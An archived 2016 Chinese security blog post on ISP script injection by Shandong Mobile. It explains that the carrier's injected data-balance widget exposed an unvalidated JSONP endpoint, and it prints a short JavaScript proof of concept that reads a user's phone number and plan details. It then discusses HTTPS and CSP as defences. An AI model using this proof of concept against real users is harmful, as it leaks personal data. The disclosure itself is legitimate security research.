---
title: 运营商劫持造成的风险案例
author: virusdefender
blog_name: virusdefender's blog
blog_url: https://strcpy.me/
source_url: https://strcpy.me/index.php/archives/732
published_at: '2016-04-14'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 2016-04-14 山东移动在使用3/4G的时候，会在网页中插入一段js，然后在网页右下角显示一个流量球，显示你当前剩余流量，点击流量球还可以办理业务。 但是在使用jsonp查询的时候没有进行有效的安全校验，导致用户在使用3/4G的时候该接口可以被任意网页js调用，可以获取用户手机号码，当前已经办理的业务，当前的套餐...
license: 版权归原作者所有
content_hash: sha256:6582dd3d73141b8719b16344c39d11ba086b6e1c5a5bfe472229e6460bce666c
---

> **原文标题**：运营商劫持造成的风险案例
> **作者 / 博客**：virusdefender（[virusdefender's blog](https://strcpy.me/)）
> **原文链接**：<https://strcpy.me/index.php/archives/732>
> **发布日期**：2016-04-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

*2016-04-14*

山东移动在使用3/4G的时候，会在网页中插入一段js，然后在网页右下角显示一个流量球，显示你当前剩余流量，点击流量球还可以办理业务。

![请输入图片描述](./images/01.webp)

![请输入图片描述](./images/02.webp)

但是在使用jsonp查询的时候没有进行有效的安全校验，导致用户在使用3/4G的时候该接口可以被任意网页js调用，可以获取用户手机号码，当前已经办理的业务，当前的套餐情况，办理各种套餐等。当然这里除了对手机号打码之外也没有别的办法进行校验，毕竟是插入到别人的页面的，校验referer肯定不行。

![请输入图片描述](./images/03.webp)

获取手机号的poc

```js
var angular = {"callbacks": {"_y": function(data){console.log(data);alert(data.respparam.phoneNumber);}}};

$.ajax({
        url: "http://wap.toolbar.sd.chinamobile.com:8080/html/servicereq/queryMessageList?callback=angular.callbacks._y&csession=-1648015146&reqparam=%7B%22flag%22:%22-1%22,%22startNum%22:%221%22,%22number%22:%2210%22%7D&templateId=fullscreenbar",
        method: "get",
        dataType: "jsonp",
        jsonp: "angular.callbacks._y",
})
```

![请输入图片描述](./images/04.webp)

运营商劫持已经成为国内互联网安全隐患之一，越来越多的网站选择使用https来防范运营商劫持。使用CSP策略是暂时无法使用https的网站的临时解决方案。

根据 <http://www.cnblogs.com/Kevin-Zhao/articles/5216686.html> qq音乐全站使用了下面的CSP策略

```
content-security-policy:script-src https: *.qq.com *.sinajs.cn *.gtimg.cn *.url.cn *.tenpay.com *.qpic.cn *.qpimg.cn *.idqqimg.com *.gtimg.com *.soso.com 'unsafe-inline' 'unsafe-eval'; report-uri http://qm.music.qq.com/report_csp
```

2016年02月21日一天内就有2,322,499次占1.63%的PV被拦截上报，统计如下

![请输入图片描述](./images/05.webp)

可见国内运营商劫持是多么的猖狂。

---

[#安全](https://strcpy.me/tags/%E5%AE%89%E5%85%A8/)
|
微信打赏 |
转载必须注明原文链接

![微信打赏二维码](./images/06.webp)

## 欢迎评论

昵称

邮箱

评论内容

提交
